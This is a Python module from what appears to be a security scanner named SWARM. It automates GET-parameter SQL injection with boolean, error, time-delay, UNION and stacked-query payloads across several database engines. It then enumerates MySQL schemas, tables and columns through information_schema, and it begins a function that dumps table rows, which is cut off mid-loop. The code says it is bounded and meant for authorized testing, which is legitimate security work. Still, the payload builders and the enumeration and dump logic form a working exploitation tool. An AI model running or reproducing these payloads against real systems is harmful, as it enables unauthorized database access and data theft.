"""Native, bounded GET SQL injection assessment techniques.

Payload construction and evidence decisions are independent of the crawler.
The caller injects SWARM's scoped HTTP transport for every active request.
"""
from __future__ import annotations

import hashlib
import json
import re
import statistics
from dataclasses import dataclass
from typing import Callable
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from swarm.engines.scanner.engine import ScannerFinding, ScannerObservation
from swarm.engines.sql.signals import analyze_sql_error_signals

MAX_UNION_COLUMNS = 20
MIN_TIME_DELTA_MS = 1500
_MARKER = "SWARM_UNION_7F3A91"
_SENSITIVE = re.compile(r"(?:pass(?:word)?|secret|token|csrf|session|auth|cookie|api[_-]?key|credential)", re.I)
_DBMS_TIME = {
    "mysql": " AND SLEEP(2)",
    "postgresql": " AND (SELECT 1 FROM pg_sleep(2)) IS NULL",
    "microsoft_sql_server": "; WAITFOR DELAY '0:0:2'--",
    "oracle": " AND 1=DBMS_PIPE.RECEIVE_MESSAGE('SWARM',2)",
}
_DBMS_DATABASE = {
    "mysql": "CONCAT('SWARM_DATABASE:',DATABASE())",
    "postgresql": "'SWARM_DATABASE:'||current_database()",
    "microsoft_sql_server": "'SWARM_DATABASE:'+DB_NAME()",
    "oracle": "'SWARM_DATABASE:'||(SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual)",
    "ibm_db2": "'SWARM_DATABASE:'||CURRENT SERVER",
}
_DBMS_VERSION = {
    "mysql": "CONCAT('SWARM_VERSION:',VERSION())",
    "postgresql": "'SWARM_VERSION:'||version()",
    "microsoft_sql_server": "'SWARM_VERSION:'+@@VERSION",
    "oracle": "'SWARM_VERSION:'||(SELECT banner FROM v$version WHERE ROWNUM=1)",
    "sqlite": "'SWARM_VERSION:'||sqlite_version()",
    "ibm_db2": "'SWARM_VERSION:'||(SELECT SERVICE_LEVEL FROM TABLE (ENV_GET_INST_INFO()) AS T)",
}

@dataclass(frozen=True, slots=True)
class SqlParameterContext:
    name: str
    original_value: str
    context: str

@dataclass(frozen=True, slots=True)
class SqlAssessmentResult:
    findings: tuple[ScannerFinding, ...]
    fingerprint: str
    fingerprint_confidence: str
    techniques_run: tuple[str, ...]
    payload_events: tuple[dict, ...]


def classify_parameter_context(name: str, value: str) -> SqlParameterContext:
    if not isinstance(name, str) or not name or len(name) > 256 or _SENSITIVE.search(name):
        raise ValueError("Invalid or sensitive parameter name.")
    if not isinstance(value, str) or not value or len(value) > 128 or not value.isascii():
        raise ValueError("Unsupported parameter value.")
    if re.fullmatch(r"-?\d+(?:\.\d+)?", value):
        context = "numeric"
    elif value.startswith('"') and value.endswith('"'):
        context = "double_quoted_string"
    elif value.startswith("'") and value.endswith("'"):
        context = "single_quoted_string"
    elif re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._-]{0,127}", value):
        context = "unquoted_token"
    else:
        context = "other"
    return SqlParameterContext(name, value, context)


def _boolean_pairs(context: SqlParameterContext, dbms: str | None):
    if context.context == "numeric":
        pairs = [("numeric_and", " AND 1=1", " AND 1=2")]
    elif context.context in {"single_quoted_string", "double_quoted_string"}:
        q = "'" if context.context == "single_quoted_string" else '"'
        pairs = [(f"{context.context}_boolean_pair", f"{q} AND {q}1{q}={q}1", f"{q} AND {q}1{q}={q}2")]
    elif context.context == "unquoted_token":
        pairs = [
            ("unquoted_token_boolean_pair", " AND 1=1", " AND 1=2"),
            ("single_quoted_string_boolean_pair", "' AND '1'='1", "' AND '1'='2"),
        ]
    else:
        pairs = [("other_boolean_pair", " AND 1=1", " AND 1=2")]
    # Add a small, DBMS-aware predicate family. Keep the number of probes
    # bounded; these are syntax alternatives, not a blind payload wordlist.
    dialect_predicates = {
        "mysql": ("mysql_integer_predicate", " AND CAST(1 AS SIGNED)=1", " AND CAST(1 AS SIGNED)=2"),
        "postgresql": ("postgres_integer_predicate", " AND CAST(1 AS INTEGER)=1", " AND CAST(1 AS INTEGER)=2"),
        "microsoft_sql_server": ("mssql_integer_predicate", " AND CONVERT(INT,1)=1", " AND CONVERT(INT,1)=2"),
        "oracle": ("oracle_integer_predicate", " AND TO_NUMBER('1')=1", " AND TO_NUMBER('1')=2"),
        "sqlite": ("sqlite_integer_predicate", " AND CAST(1 AS INTEGER)=1", " AND CAST(1 AS INTEGER)=2"),
        "ibm_db2": ("db2_integer_predicate", " AND INTEGER(1)=1", " AND INTEGER(1)=2"),
    }
    if dbms in dialect_predicates:
        pairs.append(dialect_predicates[dbms])
    if dbms == "mysql":
        if context.context in {"single_quoted_string", "unquoted_token"}:
            pairs.append(("mysql_or_boolean_pair", "' OR '1'='1", "' OR '1'='2"))
            pairs.append(("mysql_or_boolean_comment_pair",
                          "' OR '1'='1'-- ", "' OR '1'='2'-- "))
        elif context.context == "double_quoted_string":
            pairs.append(("mysql_or_boolean_pair", '" OR "1"="1', '" OR "1"="2'))
            pairs.append(("mysql_or_boolean_comment_pair",
                          '" OR "1"="1"-- ', '" OR "1"="2"-- '))
        else:
            pairs.append(("mysql_or_boolean_pair", " OR 1=1", " OR 1=2"))
            pairs.append(("mysql_or_boolean_comment_pair",
                          " OR 1=1-- ", " OR 1=2-- "))
        pairs.append(("mysql_hash_comment", " AND 1=1 #", " AND 1=2 #"))
        if context.context in {"single_quoted_string", "unquoted_token"}:
            pairs.append(("mysql_inline_scalar_subquery", "' AND (SELECT 1)=1", "' AND (SELECT 1)=2"))
        else:
            pairs.append(("mysql_inline_scalar_subquery", " AND (SELECT 1)=1", " AND (SELECT 1)=2"))
        pairs.append(("mysql_inline_comment_separator", " AND/**/1=1", " AND/**/1=2"))
    elif dbms in {"postgresql", "oracle", "sqlite", "ibm_db2"}:
        pairs.append(("ansi_line_comment", " AND 1=1-- ", " AND 1=2-- "))
    elif dbms == "microsoft_sql_server":
        pairs.append(("mssql_line_comment", " AND 1=1--", " AND 1=2--"))
    return tuple(pairs)


def _make_url(url: str, parameter: str, replacement: str) -> str:
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True, max_num_fields=256)
    indices = [i for i, (name, _value) in enumerate(pairs) if name == parameter]
    if not indices:
        raise ValueError("Selected parameter is absent from URL.")
    pairs[indices[0]] = (parameter, replacement)
    return urlunsplit((parts.scheme, parts.netloc, parts.path or "/", urlencode(pairs), ""))


def _digest(observation: ScannerObservation, original: str, tested: str) -> str:
    body = observation.body.decode("utf-8", errors="replace")
    for value in (tested, original):
        if value:
            body = body.replace(value, "<SWARM-INPUT>")
    return hashlib.sha256(body.encode("utf-8")).hexdigest()


def _union_marker_is_query_result(
    observation: ScannerObservation, submitted_value: str, marker: str = _MARKER
) -> bool:
    """Reject a UNION canary that is present only because the request was echoed."""
    body = observation.body.decode("utf-8", errors="replace")
    if marker not in body:
        return False
    # Remove complete reflected request fragments before checking whether the
    # canary remains. A page may echo the submitted input and independently
    # render a database result; rejecting the entire response would hide that
    # valid result. If the marker exists only inside the reflected fragment,
    # it disappears here and the probe is rejected.
    from html import escape as html_escape
    from urllib.parse import quote, quote_plus
    reflected_forms = (
        submitted_value,
        quote(submitted_value, safe=""),
        quote_plus(submitted_value),
        html_escape(submitted_value, quote=True),
    )
    result_body = body
    for value in reflected_forms:
        if value:
            result_body = result_body.replace(value, "")
    return marker in result_body


def _finding(url: str, parameter: str, title: str, severity: str, confidence: int,
             summary: str, evidence: dict) -> ScannerFinding:
    p = urlsplit(url)
    endpoint = urlunsplit((p.scheme, p.netloc, p.path or "/", "", ""))
    return ScannerFinding("sql_injection", title, severity, confidence, endpoint,
                          parameter, summary, json.dumps(evidence, separators=(",", ":")))


def assess_get_parameter(url: str, parameter: str, baseline: ScannerObservation,
                         request: Callable[[str], ScannerObservation], *,
                         dbms: str | None = None,
                         payload_callback: Callable[[str, str, int, int], None] | None = None
                         ) -> SqlAssessmentResult:
    """Run repeatable boolean/error/timing probes, bounded UNION marker tests,
    and metadata-only version discovery. Never queries application tables.
    """
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((v for k, v in pairs if k == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    vendor = dbms if dbms in _DBMS_VERSION else None
    findings, events, techniques = [], [], []
    filtered_statuses: set[int] = set()

    def send(value: str, technique: str, repetition: int) -> ScannerObservation:
        observation = request(_make_url(url, parameter, value))
        if observation.status_code in {403, 406, 429, 503}:
            filtered_statuses.add(observation.status_code)
        events.append({"technique": technique, "parameter": parameter, "payload": value,
                       "repetition": repetition, "status": observation.status_code})
        if payload_callback:
            payload_callback(technique, value, repetition, observation.status_code)
        return observation

    # Boolean differential across the parameter's inferred input context.
    for pair_name, true_suffix, false_suffix in _boolean_pairs(context, vendor):
        true_value, false_value = selected + true_suffix, selected + false_suffix
        true_obs, false_obs = [], []
        for repetition in (1, 2):
            true_obs.append(send(true_value, "boolean", repetition))
            false_obs.append(send(false_value, "boolean", repetition))
        base_hash = _digest(baseline, selected, selected)
        true_hashes = [_digest(x, selected, true_value) for x in true_obs]
        false_hashes = [_digest(x, selected, false_value) for x in false_obs]
        if (all(x.status_code == baseline.status_code for x in (*true_obs, *false_obs))
            and true_hashes[0] == true_hashes[1] == base_hash
            and false_hashes[0] == false_hashes[1] and false_hashes[0] != base_hash):
            findings.append(_finding(url, parameter, f"Boolean SQL injection ({context.context})",
                "high", 90, "Repeated true conditions matched baseline; repeated false conditions produced a stable differential.",
                {"method":"GET","detection":"active_boolean_differential",
                 "technique":pair_name,"context":context.context,
                 "baseline_status":baseline.status_code,
                 "true_statuses":[x.status_code for x in true_obs],
                 "false_statuses":[x.status_code for x in false_obs],
                 "baseline_normalized_sha256":base_hash,"true_normalized_sha256":true_hashes,
                 "false_normalized_sha256":false_hashes,"repeatable":True,"payload_values_stored":False}))
            break
    techniques.append("boolean")

    # Correlate newly introduced, repeatable DBMS error signatures.
    base_signals = analyze_sql_error_signals(baseline.body.decode("utf-8", errors="replace")).signals
    base_keys = {(x.vendor, x.signature) for x in base_signals}
    base_vendors = {signal.vendor for signal in base_signals}
    # One explicit vendor-specific signature is enough to select that
    # dialect's bounded verification probes, but it is not enough to call the
    # fingerprint probable. Keep confidence separate from probe selection:
    # a successful independent active technique supplies SQLi evidence, while
    # the DBMS label remains "possible" until a second signature is observed.
    candidate_vendor = next(iter(base_vendors)) if len(base_vendors) == 1 else None
    if vendor is None and candidate_vendor is not None:
        vendor = candidate_vendor
    new_signals = {}
    error_statuses = []
    error_values = [selected + "'", selected + '"']
    if vendor == "mysql":
        if context.context in {"single_quoted_string", "unquoted_token"}:
            error_values.append(selected + "' AND EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_7F3A91'))-- ")
        else:
            error_values.append(selected + " AND EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_7F3A91'))")
    for error_value in error_values:
        observations = [send(error_value, "error", n) for n in (1, 2)]
        error_statuses.extend(x.status_code for x in observations)
        filtered_statuses.update(
            x.status_code for x in observations if x.status_code in {403, 406, 429, 503}
        )
        signal_sets = [{(x.vendor, x.signature): x for x in
                        analyze_sql_error_signals(o.body.decode("utf-8", errors="replace")).signals}
                       for o in observations]
        for key in signal_sets[0].keys() & signal_sets[1].keys():
            if key not in base_keys:
                new_signals[key] = signal_sets[0][key]
    if new_signals:
        vendors = {x.vendor for x in new_signals.values()}
        if vendor is None and len(vendors) == 1:
            candidate_vendor = next(iter(vendors))
            vendor = candidate_vendor
        findings.append(_finding(url, parameter, "Possible DBMS-specific error SQLi", "high", 75,
            "A DBMS error signature appeared repeatedly after quote probes and was absent from baseline.",
            {"method":"GET","detection":"active_error_signal","technique":"repeatable_quote_error_probe",
             "dbms_signals":[{"vendor":x.vendor,"signature":x.signature} for x in new_signals.values()],
             "probe_statuses":error_statuses,"repeatable":True,"payload_values_stored":False,
             "confirmation":"candidate_requires_independent_verification"}))
    techniques.append("error")

    # Timing checks are only enabled for dialects with a delay primitive.
    if vendor in _DBMS_TIME:
        controls = [request(url).duration_ms for _ in range(2)]
        delayed = [send(selected + _DBMS_TIME[vendor], "time", n) for n in (1, 2)]
        control_median = statistics.median(controls)
        delta = statistics.median(x.duration_ms for x in delayed) - control_median
        stable_controls = max(controls) - min(controls) <= max(500, round(control_median * 0.5))
        repeatable_delay = all(x.duration_ms - control_median >= MIN_TIME_DELTA_MS for x in delayed)
        if (stable_controls and repeatable_delay and delta >= MIN_TIME_DELTA_MS
            and all(x.status_code == baseline.status_code for x in delayed)):
            findings.append(_finding(url, parameter, f"Time-based blind SQLi ({vendor})", "high", 85,
                "Two delay probes exceeded paired baseline latency by the minimum timing threshold.",
                {"method":"GET","detection":"active_time_delay","technique":"time_based_blind",
                 "dbms":vendor,"baseline_durations_ms":controls,
                 "probe_durations_ms":[x.duration_ms for x in delayed],"delta_ms":round(delta),
                 "threshold_ms":MIN_TIME_DELTA_MS,"repeatable":True,"payload_values_stored":False}))
        techniques.append("time")

    # Probe all UNION result positions together, so a marker in a later
    # rendered column is not missed. Numeric-looking values are also tested in
    # a quoted context because PHP/MySQL applications often bind them as strings.
    union_column_count = None
    union_visible_columns: tuple[int, ...] = ()
    union_quote_style: str | None = None
    union_probe_number = 0

    def request_union_shape(value: str) -> ScannerObservation:
        nonlocal union_probe_number
        union_probe_number += 1
        return send(value, "union", union_probe_number)

    if vendor == "mysql":
        union_shape = _discover_mysql_union_shape(
            selected, context, request_union_shape, baseline=baseline
        )
        if union_shape is not None:
            union_column_count, union_visible_columns, union_quote_style = union_shape
    else:
        union_prefix = (
            selected + " UNION ALL SELECT " if context.context == "numeric"
            else selected + '" UNION ALL SELECT ' if context.context == "double_quoted_string"
            else selected + "' UNION ALL SELECT "
        )
        for columns in range(1, 6):
            expressions = [f"'{_MARKER}'"] + ["NULL"] * (columns - 1)
            union_value = union_prefix + ",".join(expressions) + "-- "
            observed = send(union_value, "union", columns)
            if (observed.status_code == baseline.status_code
                    and _union_marker_is_query_result(observed, union_value)):
                confirmation = send(union_value, "union", columns)
                if (confirmation.status_code == baseline.status_code
                        and _union_marker_is_query_result(confirmation, union_value)):
                    union_column_count = columns
                    union_visible_columns = (0,)
                    union_quote_style = _mysql_default_quote_style(context)
                    break
    if union_column_count is not None:
        findings.append(_finding(url, parameter, f"UNION SQL injection ({union_column_count} columns)", "high", 90,
            "A repeatable canary was returned through one or more rendered UNION result columns.",
            {"method":"GET","detection":"active_union_marker","technique":"union_column_probe",
             "column_count":union_column_count,"visible_columns":[index + 1 for index in union_visible_columns],
             "quote_style":union_quote_style,"marker_reflected":True,"payload_values_stored":False}))
    techniques.append("union")

    # MySQL stacked-query capability check: a constant SELECT marker only.
    # No table access, writes, DDL, file functions, or data extraction.
    if vendor == "mysql":
        stacked_marker = "SWARM_STACKED_7F3A91"
        if context.context in {"single_quoted_string", "unquoted_token"}:
            stacked_value = selected + "';SELECT '" + stacked_marker + "'-- "
        else:
            stacked_value = selected + ";SELECT '" + stacked_marker + "'"
        stacked_observation = send(stacked_value, "stacked", 1)
        if stacked_marker.encode("ascii") in stacked_observation.body:
            findings.append(_finding(url, parameter, "MySQL stacked-query execution signal", "high", 85,
                "A read-only constant SELECT marker was returned after a stacked statement separator; no application data was queried.",
                {"method":"GET","detection":"mysql_stacked_constant_marker","technique":"stacked_read_only_select",
                 "marker_reflected":True,"read_only":True,"payload_values_stored":False}))
    techniques.append("stacked")

    # Inline scalar-subquery syntax is tracked separately from simple predicates.
    techniques.append("inline")

    # Version-only metadata expression. No application table names or rows are queried.
    if vendor and union_column_count is not None:
        version_expr = _DBMS_VERSION[vendor]
        version_value = _mysql_metadata_union_value(
            selected, context, version_expr, union_column_count,
            quote_style=union_quote_style, expression_index=union_visible_columns[0],
        )
        observed = send(version_value, "enumeration", 1)
        match = re.search(r"SWARM_VERSION:([^<\r\n]{1,160})",
                          observed.body.decode("utf-8", errors="replace"), re.I)
        if match:
            banner = " ".join(match.group(1).split())[:160]
            findings.append(_finding(url, parameter, f"DBMS version metadata exposed ({vendor})", "info", 80,
                "A DBMS version expression was evaluated and its banner reflected; no application records were queried.",
                {"method":"GET","detection":"dbms_version_metadata","technique":"version_banner",
                 "dbms":vendor,"version_banner":banner,"payload_values_stored":False}))
        if vendor in _DBMS_DATABASE:
            database_expression = (
                "CONCAT('SWARM_DATABASE_BEGIN:',HEX(DATABASE()),':SWARM_DATABASE_END')"
                if vendor == "mysql" else _DBMS_DATABASE[vendor]
            )
            database_value = _mysql_metadata_union_value(
                selected, context, database_expression, union_column_count,
                quote_style=union_quote_style, expression_index=union_visible_columns[0],
            )
            database_observation = send(database_value, "enumeration", 2)
            if vendor == "mysql":
                database_name = _mysql_database_result_value(database_observation, database_value)
            else:
                db_match = re.search(
                    r"SWARM_DATABASE:([^<\r\n]{1,128})",
                    database_observation.body.decode("utf-8", errors="replace"), re.I,
                )
                database_name = " ".join(db_match.group(1).split())[:128] if db_match else None
            if database_name:
                findings.append(_finding(url, parameter, f"Current database metadata exposed ({vendor})", "info", 80,
                    "The DBMS current-database expression returned a validated database identifier; no application tables or records were queried.",
                    {"method":"GET","detection":"dbms_database_metadata","technique":"current_database",
                     "dbms":vendor,"database_name":database_name,
                     "metadata_marker":"hex_delimited_result" if vendor == "mysql" else "named_result_marker",
                     "payload_values_stored":False}))
    techniques.append("enumeration")
    if filtered_statuses:
        techniques.append("request_filter_interference")
        events.append({
            "technique": "request_filter_interference",
            "statuses": sorted(filtered_statuses),
            "note": "One or more SQLi probes received a common filtering or rate-limit status; negative results are inconclusive.",
        })
    fingerprint_vendor = vendor or candidate_vendor
    vendor_signatures = {
        signal.signature for signal in (*base_signals, *new_signals.values())
        if fingerprint_vendor and signal.vendor == fingerprint_vendor
    }
    fingerprint_confidence = (
        "probable" if len(vendor_signatures) >= 2
        else "possible" if len(vendor_signatures) == 1
        else "low" if base_vendors
        else "unknown"
    )
    return SqlAssessmentResult(tuple(findings), fingerprint_vendor or "Not identified",
                               fingerprint_confidence, tuple(techniques), tuple(events))


@dataclass(frozen=True, slots=True)
class MySQLMetadataResult:
    """Bounded, repeatable MySQL schema metadata; never contains application rows."""

    database_name: str
    schemas: tuple[str, ...]
    tables: tuple[str, ...]
    columns: tuple[tuple[str, str], ...]
    evidence: tuple[dict, ...]


def _mysql_default_quote_style(context: SqlParameterContext) -> str:
    if context.context == "numeric":
        return "numeric"
    if context.context == "double_quoted_string":
        return "double"
    return "single"


def _mysql_union_quote_styles(context: SqlParameterContext) -> tuple[str, ...]:
    if context.context == "numeric":
        # Numeric-looking parameters are frequently compared as quoted strings
        # by PHP applications (the supplied sqlmap example is exactly this case).
        return ("single", "numeric", "double")
    if context.context == "double_quoted_string":
        return ("double", "single")
    return ("single", "double")


def _mysql_metadata_union_value(
    selected: str, context: SqlParameterContext, expression: str | tuple[str, ...],
    union_columns: int, *, quote_style: str | None = None, expression_index: int = 0,
) -> str:
    if not 1 <= union_columns <= MAX_UNION_COLUMNS:
        raise ValueError("UNION column count is outside the supported bound.")
    style = quote_style or _mysql_default_quote_style(context)
    if style == "single":
        prefix = selected + "' UNION ALL SELECT "
    elif style == "double":
        prefix = selected + '" UNION ALL SELECT '
    elif style == "numeric":
        prefix = selected + " UNION ALL SELECT "
    else:
        raise ValueError("Unsupported MySQL parameter quoting context.")
    if isinstance(expression, tuple):
        if len(expression) != union_columns or any(not isinstance(item, str) for item in expression):
            raise ValueError("UNION expression count does not match the discovered shape.")
        expressions = expression
    else:
        if not isinstance(expression_index, int) or isinstance(expression_index, bool) or not 0 <= expression_index < union_columns:
            raise ValueError("UNION result column is outside the discovered shape.")
        values = ["NULL"] * union_columns
        values[expression_index] = expression
        expressions = tuple(values)
    return prefix + ",".join(expressions) + "-- "


def _discover_mysql_union_shape(
    selected: str, context: SqlParameterContext,
    request_value: Callable[[str], ScannerObservation],
    report: Callable[[str, int, ScannerObservation], None] | None = None,
    baseline: ScannerObservation | None = None,
) -> tuple[int, tuple[int, ...], str] | None:
    """Find a repeatable UNION width and rendered result columns using canaries only."""
    repetition = 0
    baseline_body = baseline.body.decode("utf-8", errors="replace") if baseline else ""
    for quote_style in _mysql_union_quote_styles(context):
        for count in range(1, MAX_UNION_COLUMNS + 1):
            markers = (_MARKER, *(f"SWARM_UCOL_{index:02d}_7F3A91" for index in range(2, count + 1)))
            if any(marker in baseline_body for marker in markers):
                continue
            expressions = tuple(f"CONVERT('{marker}' USING utf8mb4) COLLATE utf8mb4_bin" for marker in markers)
            payload = _mysql_metadata_union_value(
                selected, context, expressions, count, quote_style=quote_style
            )
            first = request_value(payload)
            repetition += 1
            if report is not None:
                report(payload, repetition, first)
            visible = tuple(
                index for index, marker in enumerate(markers)
                if _union_marker_is_query_result(first, payload, marker)
            )
            if not visible:
                continue
            second = request_value(payload)
            repetition += 1
            if report is not None:
                report(payload, repetition, second)
            confirmed = tuple(
                index for index, marker in enumerate(markers)
                if _union_marker_is_query_result(second, payload, marker)
            )
            if first.status_code == second.status_code and visible == confirmed:
                return count, visible, quote_style
    return None


def _mysql_metadata_value(
    observation: ScannerObservation, marker: str, submitted_value: str
) -> str | None:
    """Extract a result marker only after removing complete reflected input."""
    if not 200 <= observation.status_code < 300:
        return None
    from html import unescape
    from urllib.parse import unquote, unquote_plus, quote, quote_plus

    body = unescape(observation.body.decode("utf-8", errors="replace"))
    reflected_forms = {
        submitted_value, quote(submitted_value, safe=""), quote_plus(submitted_value),
        unquote(submitted_value), unquote_plus(submitted_value),
        submitted_value.replace(" ", "%20"), submitted_value.replace(" ", "+"),
    }
    for reflected in reflected_forms:
        if reflected:
            body = body.replace(reflected, "")
    if re.search(
        r"(?:SQL syntax|syntax error|SQLSTATE|mysql_fetch|mysqli?_|"
        r"PDOException|unterminated quoted|near .{0,160} at line \d+)",
        body, re.I,
    ):
        return None
    matches = list(re.finditer(re.escape(marker), body, re.I))
    if len(matches) != 1:
        return None
    tail = body[matches[0].end():]
    value = re.split(r"[<\r\n]", tail, maxsplit=1)[0]
    value = " ".join(value.split()).strip()
    return value[:4096] if value else None


def _mysql_database_result_value(
    observation: ScannerObservation, submitted_value: str,
) -> str | None:
    """Read a hex-encoded DATABASE() result, never a reflected SQL fragment."""
    raw = _mysql_metadata_value(observation, "SWARM_DATABASE_BEGIN:", submitted_value)
    if raw is None:
        return None
    raw = raw.split(":SWARM_DATABASE_END", 1)[0]
    if not re.fullmatch(r"(?:[0-9a-fA-F]{2}){1,64}", raw):
        return None
    try:
        value = bytes.fromhex(raw).decode("utf-8")
    except (ValueError, UnicodeDecodeError):
        return None
    if not value or len(value) > 64 or any(ord(char) < 32 for char in value):
        return None
    return value


def _decode_mysql_hex_list(raw: str, limit: int) -> tuple[str, ...]:
    values = []
    for token in raw.split(",")[:limit]:
        if not token or len(token) > 1024 or not re.fullmatch(r"(?:[0-9a-fA-F]{2})+", token):
            continue
        try:
            value = bytes.fromhex(token).decode("utf-8")
        except (ValueError, UnicodeDecodeError):
            continue
        if value:
            values.append(value[:128])
    return tuple(dict.fromkeys(values))


def enumerate_mysql_metadata(
    url: str, parameter: str, request: Callable[[str], ScannerObservation], *,
    union_columns: int | None = None, database_name: str | None = None,
    table_name: str | None = None,
    payload_callback: Callable[[str, str, int, int], None] | None = None,
    include_schemas: bool = True, include_tables: bool = True,
    baseline: ScannerObservation | None = None,
) -> MySQLMetadataResult:
    """Automatically infer a usable UNION shape and enumerate bounded MySQL metadata."""
    if table_name is not None and (
        not isinstance(table_name, str) or not table_name or len(table_name.encode("utf-8")) > 64
    ):
        raise ValueError("Select a valid table name before column enumeration.")
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((value for name, value in pairs if name == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    if union_columns is not None and (
        not isinstance(union_columns, int) or isinstance(union_columns, bool)
        or not 1 <= union_columns <= MAX_UNION_COLUMNS
    ):
        raise ValueError("UNION column count is outside the supported bound.")

    def report(value: str, repetition: int, observation: ScannerObservation) -> None:
        if payload_callback is not None:
            payload_callback("enumeration", value, repetition, observation.status_code)

    quote_style = _mysql_default_quote_style(context)
    visible_columns = (0,)
    if union_columns is None:
        shape = _discover_mysql_union_shape(
            selected, context,
            lambda value: request(_make_url(url, parameter, value)),
            report, baseline,
        )
        if shape is None:
            raise ValueError(
                "No repeatable UNION result was found across 1–20 columns and supported quoting contexts."
            )
        union_columns, visible_columns, quote_style = shape
    if not isinstance(union_columns, int) or isinstance(union_columns, bool) or not 1 <= union_columns <= MAX_UNION_COLUMNS:
        raise ValueError("No repeatable UNION query result was verified; metadata enumeration is inconclusive.")

    result_column = visible_columns[0]

    def run_query(label: str, marker: str, expression: str, repetition: int) -> str:
        value = _mysql_metadata_union_value(
            selected, context, expression, union_columns,
            quote_style=quote_style, expression_index=result_column,
        )
        extracted_values = []
        for attempt in (1, 2):
            observation = request(_make_url(url, parameter, value))
            if payload_callback is not None:
                payload_callback("enumeration", value, repetition + attempt - 1, observation.status_code)
            extracted = _mysql_metadata_value(observation, marker, value)
            if extracted is None:
                raise ValueError(f"MySQL {label} metadata was not returned; result is inconclusive.")
            extracted_values.append(extracted)
        if extracted_values[0] != extracted_values[1]:
            raise ValueError(f"MySQL {label} metadata was not repeatable; result is inconclusive.")
        return extracted_values[0]

    # Listing schemas/databases does not depend on DATABASE(). The operator
    # selects a schema from this list before asking SWARM for its tables.
    if database_name is None and (include_tables or table_name is not None):
        database_expression = "CONCAT('SWARM_DATABASE_BEGIN:',HEX(DATABASE()),':SWARM_DATABASE_END')"
        database_value = _mysql_metadata_union_value(
            selected, context, database_expression, union_columns,
            quote_style=quote_style, expression_index=result_column,
        )
        database_observations = []
        for attempt in (1, 2):
            observation = request(_make_url(url, parameter, database_value))
            report(database_value, attempt, observation)
            database_observations.append(_mysql_database_result_value(observation, database_value))
        if database_observations[0] is None or database_observations[0] != database_observations[1]:
            raise ValueError("Current database could not be validated from repeatable query output.")
        database_name = database_observations[0]
    database_name = database_name or ""
    if database_name and (
        len(database_name.encode("utf-8")) > 64 or any(ord(c) < 32 for c in database_name)
    ):
        raise ValueError("Current database identifier is invalid or unavailable.")

    database_hex = database_name.encode("utf-8").hex()
    schemas_expr = (
        "CONCAT('SWARM_SCHEMAS:',COALESCE((SELECT GROUP_CONCAT(HEX(schema_name) "
        "ORDER BY schema_name SEPARATOR 0x2c) FROM (SELECT schema_name "
        "FROM information_schema.schemata ORDER BY schema_name LIMIT 50) "
        "AS swarm_schema_rows),''))"
    )
    tables_expr = (
        "CONCAT('SWARM_TABLES:',COALESCE((SELECT GROUP_CONCAT(HEX(table_name) "
        "ORDER BY table_name SEPARATOR 0x2c) FROM (SELECT table_name "
        f"FROM information_schema.tables WHERE table_schema=0x{database_hex} "
        "ORDER BY table_name LIMIT 100) AS swarm_table_rows),''))"
    )
    schemas = _decode_mysql_hex_list(
        run_query("schema", "SWARM_SCHEMAS:", schemas_expr, 1), 50
    ) if include_schemas else ()
    if include_tables and not database_name:
        raise ValueError("Select a database before enumerating its tables.")
    tables = _decode_mysql_hex_list(
        run_query("table", "SWARM_TABLES:", tables_expr, 3), 100
    ) if include_tables else ()

    columns: tuple[tuple[str, str], ...] = ()
    if table_name is not None:
        table_hex = table_name.encode("utf-8").hex()
        columns_expr = (
            "CONCAT('SWARM_COLUMNS:',COALESCE((SELECT GROUP_CONCAT("
            "HEX(CONCAT(column_name,0x3a,column_type)) ORDER BY ordinal_position "
            "SEPARATOR 0x2c) FROM (SELECT column_name,column_type,ordinal_position "
            "FROM information_schema.columns "
            f"WHERE table_schema=0x{database_hex} AND table_name=0x{table_hex} "
            "ORDER BY ordinal_position LIMIT 100) AS swarm_column_rows),''))"
        )
        columns_raw = run_query("column", "SWARM_COLUMNS:", columns_expr, 5)
        columns = tuple(
            (name[:128], data_type[:128])
            for item in _decode_mysql_hex_list(columns_raw, 100)
            for name, separator, data_type in [item.partition(":")]
            if separator and name and data_type
        )

    return MySQLMetadataResult(
        database_name=database_name, schemas=schemas, tables=tables, columns=columns,
        evidence=(
            {"source": "information_schema.schemata", "limit": 50},
            {"source": "information_schema.tables", "database": database_name, "limit": 100},
            *(
                ({"source": "information_schema.columns", "database": database_name,
                  "table": table_name, "limit": 100},)
                if table_name is not None else ()
            ),
        ),
    )


def dump_mysql_table_data(
    url: str, parameter: str, request: Callable[[str], ScannerObservation], *,
    database_name: str, table_name: str, columns: tuple[str, ...],
    union_columns: int | None = None, max_rows: int = 50,
    payload_callback: Callable[[str, str, int, int], None] | None = None,
) -> tuple[tuple[str, ...], ...]:
    """Retrieve a bounded sample from explicitly selected columns in an authorized lab."""
    if not database_name or len(database_name.encode("utf-8")) > 64 or any(ord(c) < 32 for c in database_name):
        raise ValueError("Invalid selected database.")
    if not table_name or len(table_name.encode("utf-8")) > 64:
        raise ValueError("Invalid selected table.")
    if not isinstance(columns, tuple) or not 1 <= len(columns) <= 5:
        raise ValueError("Select between one and five columns.")
    if any(not isinstance(name, str) or not name or len(name.encode("utf-8")) > 64 for name in columns):
        raise ValueError("Invalid selected column.")
    if not isinstance(max_rows, int) or isinstance(max_rows, bool) or not 1 <= max_rows <= 50:
        raise ValueError("Dump row limit must be between 1 and 50.")
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((value for name, value in pairs if name == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    if union_columns is None:
        marker = _MARKER
        for count in range(1, MAX_UNION_COLUMNS + 1):
            probe = _mysql_metadata_union_value(selected, context, f"'{marker}'", count)
            first = request(_make_url(url, parameter, probe))
            second = request(_make_url(url, parameter, probe))
